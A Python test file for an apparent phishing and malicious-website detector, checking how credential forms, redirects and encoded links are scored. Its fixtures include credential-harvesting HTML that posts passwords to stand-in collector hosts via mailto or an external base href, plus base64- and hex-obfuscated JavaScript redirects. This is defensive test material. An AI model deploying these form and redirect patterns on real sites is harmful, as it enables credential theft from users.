"""W22 generalized website detection tests (dev fixtures only)."""
from __future__ import annotations
from app.domain.checks import CheckKind, CheckRequest
from app.domain.taxonomy import ThreatCategory as C
from app.services.deep_analysis import apply_job_result
from app.services.risk_core import evaluate_risk_core
from app.worker import website_intel as wi

def _apply(url: str, html: str, chain: list | None = None):
    base = evaluate_risk_core(CheckRequest(kind=CheckKind.LINK, url=url))
    if base.pending_jobs: base = base.model_copy(update={"pending_jobs": []})
    site = wi.analyze_website(url, url, html, chain or [])
    result = {"valid": True, "ok": True, "final_url": url, "status_code": 200, "redirect_count": 0,
              "redirect_chain": chain or [], "used_http": url.startswith("http://"), "ip_literal": False,
              "punycode": False, "has_password_form": site["credential_fields"] > 0, "website_intel": site}
    return apply_job_result(base, result), site

def _p(title: str, body: str, head: str = "") -> str:
    return f"<html><head><title>{title}</title>{head}</head><body>{body}</body></html>"
def test_brandless_opaque_host_credential_form_is_flagged() -> None:
    html = _p("Iniciar sesión", '<form action="/login"><input type="email" name="email"><input type="password" name="password"><button>Siguiente</button></form><p>Correo electrónico y contraseña</p>')
    rec, site = _apply("https://casowsid9302.com/", html)
    assert "credential_harvesting" in site["signals"] and rec.risk_band.value in {"suspicious", "high"}
    assert C.CREDENTIAL_HARVESTING in {c.category for c in rec.threat_classifications}

def test_ordinary_branded_domain_login_is_not_flagged() -> None:
    html = _p("Northwind Logistics Portal", '<form action="/session"><input type="email" name="email"><input type="password" name="password"><button>Sign in</button></form><p>Email Password Sign in</p>')
    rec, site = _apply("https://portal.northwind-logistics.com/login", html)
    assert rec.risk_band.value == "low" and "credential_harvesting" not in site["signals"]
def test_mailto_credential_form_action_is_risky() -> None:
    html = _p("Verify your account", '<form action="mailto:drop@collector.example" method="post"><input type="email" name="email"><input type="password" name="password"></form>')
    rec, site = _apply("https://ordinary-site.example/verify", html)
    assert site["credential_fields"] == 1 and rec.risk_band.value in {"suspicious", "high"}
    assert any(f["code"] == "website_form_action_mismatch" for f in site["findings"])

def test_external_base_href_changes_relative_form_destination() -> None:
    html = _p("Secure account", '<base href="https://collector.example/gate/"><form action="submit"><input type="password" name="password"></form>', '<base href="https://collector.example/gate/">')
    rec, site = _apply("https://brand-lookalike.example/account", html)
    assert any(f["external_host"] and f["credential_fields"] for f in site["forms"])
    assert any(f["code"] == "website_form_action_mismatch" for f in site["findings"])

def test_title_org_mismatch_with_password_form_is_context() -> None:
    html = _p("Pair Networks Account Control Center", '<form action="/login"><input type="text" name="username"><input type="password" name="password"></form><p>Login Username Password</p>')
    rec, site = _apply("https://autoconfig.sp-ms.com/", html)
    assert "credential_harvesting" in site["signals"]
def test_obfuscated_js_redirect_is_contextual_behavior_anchor() -> None:
    html = _p("Loading", '<p>Please wait</p><script>document.location=atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUvbGFuZGluZw==");</script>')
    rec, site = _apply("https://plain-shell.example/out", html)
    assert site["behaviors"]["js_obfuscated_redirect"] is True and rec.risk_band.value in {"suspicious", "high"}

def test_hex_escaped_js_redirect_is_decoded() -> None:
    html = _p("Continue", '<p>Continue</p><script>location.href="\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2fclaim.example\\x2fgift";</script>')
    rec, site = _apply("https://plain-shell.example/continue", html)
    assert site["behaviors"]["js_redirect"] is True and rec.risk_band.value in {"suspicious", "high"}

def test_double_encoded_nested_link_is_flagged_but_plain_tracking_is_not() -> None:
    bad = _p("Continue", '<a href="https://relay.example/out?url=https%253A%252F%252Fclaim.example%252Fgift">Continue</a>')
    rec, site = _apply("https://relay.example/out", bad)
    assert site["behaviors"]["double_encoded_link"] is True and rec.risk_band.value in {"suspicious", "high"}
    good = _p("Shop", '<a href="https://relay.example/out?url=https%3A%2F%2Fshop.example%2Fproduct%3Fref%3D1">View product</a>')
    rec2, site2 = _apply("https://relay.example/out", good)
    assert rec2.risk_band.value == "low"
def test_url_and_redirect_chain_decode_obfuscated_hops() -> None:
    from app.services.url_intel import analyze_url, assess_redirect_chain
    from app.domain.decisions import ReasonCode
    u = analyze_url("https://relay.example/go?url=https%253A%252F%252Fclaim.example%252Flogin")
    assert any(h[0] is ReasonCode.DECEPTIVE_URL_STRUCTURE and "double_encoded" in h[4] for h in u.hits)
    chain = [{"url": "https://a.example/start?next=https%253A%252F%252Fb.example", "host": "a.example", "scheme": "https"},
             {"url": "http://b.example/login", "host": "b.example", "scheme": "http"}]
    _, hits, _ = assess_redirect_chain(chain)
    refs = {h[4] for h in hits}
    assert {"redirect:obfuscated_hop", "redirect:scheme_downgrade"} <= refs
